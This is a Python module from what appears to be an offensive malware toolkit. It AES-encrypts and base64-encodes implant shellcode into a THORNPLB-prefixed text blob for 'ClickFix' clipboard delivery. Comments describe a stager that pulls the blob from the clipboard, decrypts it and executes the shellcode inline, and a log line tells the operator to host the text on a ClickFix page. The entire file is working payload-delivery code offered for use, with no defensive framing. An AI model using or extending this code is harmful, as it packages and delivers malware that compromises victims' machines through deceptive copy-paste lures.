# bab/clipboard.py — emit an AES-encrypted, base64-encoded implant blob for
# ClickFix clipboard delivery.  The stager reads clipboard text, finds the
# THORNPLB magic, base64-decodes, AES-decrypts to shellcode, and executes inline.
#
# This reuses the same AES-256-CBC transport key/IV as the ZIP smuggler
# (bab/zip.py) and the same shellcode artifact (backdoors/implant/beacon.bin,
# i.e. the ThornLDR-wrapped implant), so the only thing that changes vs the
# ZIP-embedded path is the transport channel: clipboard text instead of a
# hidden ZIP blob.

import base64
from pathlib import Path

from .ui     import section, ok, err, info
from .config import IMPLANT_OUT

CLIP_MAGIC = "THORNPLB"   # text prefix the stager looks for on the clipboard


def _aes_cbc_encrypt(data: bytes, key: bytes, iv: bytes) -> bytes:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad as pkcs7_pad
    return AES.new(key, AES.MODE_CBC, iv).encrypt(pkcs7_pad(data, AES.block_size))


def emit_blob(cfg: dict) -> bool:
    """Read the built implant shellcode, AES-encrypt it, base64-encode, and
    write a THORNPLB-prefixed text blob to backdoors/implant/<name>.b64.

    The implant (build_implant) must have run first so beacon.bin exists.
    """
    section("Emit Clipboard Blob")

    impl_name = cfg.get("implant_filename", "").strip()
    src = IMPLANT_OUT / ((impl_name + ".bin") if impl_name else "beacon.bin")
    if not src.exists():
        src = IMPLANT_OUT / "beacon.bin"
    if not src.exists():
        err("beacon.bin not found — build the implant first")
        return False

    key = cfg["key"].encode().ljust(32, b'\x00')[:32]
    iv  = cfg["iv"].encode().ljust(16,  b'\x00')[:16]

    raw = src.read_bytes()
    try:
        encrypted = _aes_cbc_encrypt(raw, key, iv)
    except ImportError as e:
        err(str(e))
        return False

    b64 = base64.b64encode(encrypted).decode("ascii")
    blob = CLIP_MAGIC + b64

    IMPLANT_OUT.mkdir(parents=True, exist_ok=True)
    out_name = (impl_name or "beacon") + ".b64"
    out = IMPLANT_OUT / out_name
    out.write_text(blob, encoding="ascii")

    info(f"Shellcode: {len(raw):,} bytes → AES: {len(encrypted):,} bytes → base64: {len(b64):,} chars")
    ok(f"backdoors/implant/{out.name}  ({out.stat().st_size // 1024} KB)")
    info("Host this text on your ClickFix page; the stager reads it from the clipboard.")
    return True
